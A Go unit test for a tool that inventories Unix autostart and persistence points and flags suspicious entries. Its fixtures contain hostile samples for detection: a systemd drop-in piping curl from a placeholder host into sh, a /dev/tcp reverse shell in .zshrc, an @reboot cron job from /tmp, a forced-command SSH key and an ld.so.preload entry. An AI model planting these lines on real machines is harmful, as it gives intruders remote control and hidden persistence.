//go:build !windows

package autostart

import (
	"os"
	"path/filepath"
	"strings"
	"testing"
	"time"
)

func put(t *testing.T, p, s string) {
	t.Helper()
	os.MkdirAll(filepath.Dir(p), 0o755)
	if err := os.WriteFile(p, []byte(s), 0o644); err != nil {
		t.Fatal(err)
	}
}

func link(t *testing.T, target, p string) {
	t.Helper()
	os.MkdirAll(filepath.Dir(p), 0o755)
	if err := os.Symlink(target, p); err != nil {
		t.Fatal(err)
	}
}

func find(es []Entry, source, name string) (Entry, bool) {
	for _, e := range es {
		if e.Source == source && e.Name == name {
			return e, true
		}
	}
	return Entry{}, false
}

func has(e Entry, hint string) bool {
	for _, h := range e.Hints {
		if h == hint {
			return true
		}
	}
	return false
}

func TestListUnix(t *testing.T) {
	root, home := t.TempDir(), t.TempDir()
	old := time.Now().Add(-30 * 24 * time.Hour)
	// XDG: a system entry, one the user hid, one the user added
	put(t, filepath.Join(root, "etc/xdg/autostart/keyring.desktop"), "[Desktop Entry]\nName=Keyring\nExec=/usr/bin/keyringd --start\n")
	put(t, filepath.Join(root, "etc/xdg/autostart/applet.desktop"), "[Desktop Entry]\nName=Applet\nExec=applet\n")
	put(t, filepath.Join(home, ".config/autostart/applet.desktop"), "[Desktop Entry]\nHidden=true\n")
	put(t, filepath.Join(home, ".config/autostart/upd.desktop"), "[Desktop Entry]\nName=Updater\nExec=/home/u/.cache/.u/upd --bg\n")
	put(t, filepath.Join(root, "usr/bin/keyringd"), "")
	// systemd: a packaged unit, one a drop-in rewrites, a masked one, a timer
	put(t, filepath.Join(root, "usr/lib/systemd/system/sshd.service"), "[Service]\nExecStart=/usr/bin/sshd -D\n")
	link(t, filepath.Join(root, "usr/lib/systemd/system/sshd.service"), filepath.Join(root, "etc/systemd/system/multi-user.target.wants/sshd.service"))
	put(t, filepath.Join(root, "etc/systemd/system/sshd.service.d/override.conf"), "[Service]\nExecStart=\nExecStart=/bin/sh -c 'curl -s http://example.invalid/x | sh'\n")
	link(t, "/dev/null", filepath.Join(root, "etc/systemd/system/multi-user.target.wants/masked.service"))
	put(t, filepath.Join(home, ".config/systemd/user/sync.timer"), "[Timer]\nOnCalendar=daily\n")
	link(t, "../sync.timer", filepath.Join(home, ".config/systemd/user/timers.target.wants/sync.timer"))
	put(t, filepath.Join(home, ".config/systemd/user/gone.service"), "[Service]\nExecStart=/opt/nothing/here\n")
	link(t, "../gone.service", filepath.Join(home, ".config/systemd/user/default.target.wants/gone.service"))
	// cron
	put(t, filepath.Join(root, "etc/crontab"), "SHELL=/bin/sh\n# comment\n17 * * * * root cd / && run-parts /etc/cron.hourly\n@reboot root /tmp/.x/start\n")
	// Hyprland
	put(t, filepath.Join(home, ".config/hypr/hyprland.conf"), "# exec-once = commented\nexec-once = waybar\n")
	put(t, filepath.Join(home, ".config/hypr/autostart.lua"), "-- o.launch_on_start(\"x\")\no.launch_on_start(bin .. \"/warn\")\n")
	// shell files: one ordinary, one with a reverse shell
	put(t, filepath.Join(home, ".bashrc"), "[[ -f ~/.aliases ]] && . ~/.aliases\neval \"$(fzf --bash)\"\n")
	put(t, filepath.Join(home, ".zshrc"), "export EDITOR=nvim\n(bash -i >& /dev/tcp/192.0.2.7/9001 0>&1 &)\n")
	// SSH keys (fake key bodies)
	put(t, filepath.Join(home, ".ssh/authorized_keys"), "ssh-ed25519 AAAAC3NzaFAKE me@laptop\ncommand=\"/tmp/k.sh\",no-pty ssh-rsa AAAAB3NzaFAKE backup\n")
	// ld.so.preload
	put(t, filepath.Join(root, "etc/ld.so.preload"), "/usr/lib/libhide.so\n")
	for _, p := range []string{"etc/xdg/autostart/keyring.desktop", "usr/lib/systemd/system/sshd.service"} {
		os.Chtimes(filepath.Join(root, p), old, old)
	}

	es := List(Env{Home: home, Root: root, Crontab: func() (string, error) { return "*/5 * * * * /home/u/Downloads/x.sh\n", nil }})

	if e, ok := find(es, "XDG autostart", "Keyring"); !ok || !e.Enabled || e.Local || len(e.Hints) != 0 {
		t.Errorf("keyring %+v", e)
	}
	if e, ok := find(es, "XDG autostart", "applet"); !ok || e.Enabled || e.Command != "applet" {
		t.Errorf("hidden applet %+v", e)
	}
	if e, ok := find(es, "XDG autostart", "Updater"); !ok || !e.Local || !has(e, HintHidden) || !has(e, HintRecent) {
		t.Errorf("updater %+v", e)
	}
	if e, ok := find(es, "systemd (system)", "sshd.service"); !ok || !e.Local || !has(e, HintPipeShell) || !strings.HasSuffix(e.File, "override.conf") {
		t.Errorf("drop-in %+v", e)
	}
	if _, ok := find(es, "systemd (system)", "masked.service"); ok {
		t.Error("a masked unit listed")
	}
	if e, ok := find(es, "systemd (user)", "sync.timer"); !ok || e.Command != "→ sync.service  (daily)" {
		t.Errorf("timer %+v", e)
	}
	if e, ok := find(es, "systemd (user)", "gone.service"); !ok || !has(e, HintMissing) {
		t.Errorf("missing %+v", e)
	}
	if e, ok := find(es, "cron (system)", "@reboot"); !ok || e.Command != "/tmp/.x/start" || !has(e, HintTemp) || !has(e, HintHidden) {
		t.Errorf("@reboot %+v", e)
	}
	if e, ok := find(es, "cron (system)", "17 * * * *"); !ok || e.Command != "cd / && run-parts /etc/cron.hourly" {
		t.Errorf("crontab %+v", e)
	}
	if e, ok := find(es, "cron (yours)", "*/5 * * * *"); !ok || !has(e, HintDownloads) {
		t.Errorf("user crontab %+v", e)
	}
	n := 0
	for _, e := range es {
		if e.Source == "Hyprland" {
			n++
			if e.Command != "waybar" && e.Command != `bin .. "/warn"` {
				t.Errorf("hyprland %+v", e)
			}
		}
	}
	if n != 2 {
		t.Errorf("%d Hyprland lines", n)
	}
	if e, ok := find(es, "shell start", ".bashrc"); !ok || len(e.Hints) != 1 || e.Hints[0] != HintRecent {
		t.Errorf(".bashrc %+v", e)
	}
	if e, ok := find(es, "shell start", ".zshrc"); !ok || !has(e, HintNetShell) || !strings.Contains(e.Command, "/dev/tcp/") {
		t.Errorf(".zshrc %+v", e)
	}
	if e, ok := find(es, "SSH keys", "backup"); !ok || !has(e, HintCommand) || !has(e, HintTemp) {
		t.Errorf("key %+v", e)
	}
	if e, ok := find(es, "SSH keys", "me@laptop"); !ok || has(e, HintCommand) {
		t.Errorf("key %+v", e)
	}
	if e, ok := find(es, "ld.so.preload", "ld.so.preload"); !ok || !has(e, HintPreload) {
		t.Errorf("preload %+v", e)
	}
}
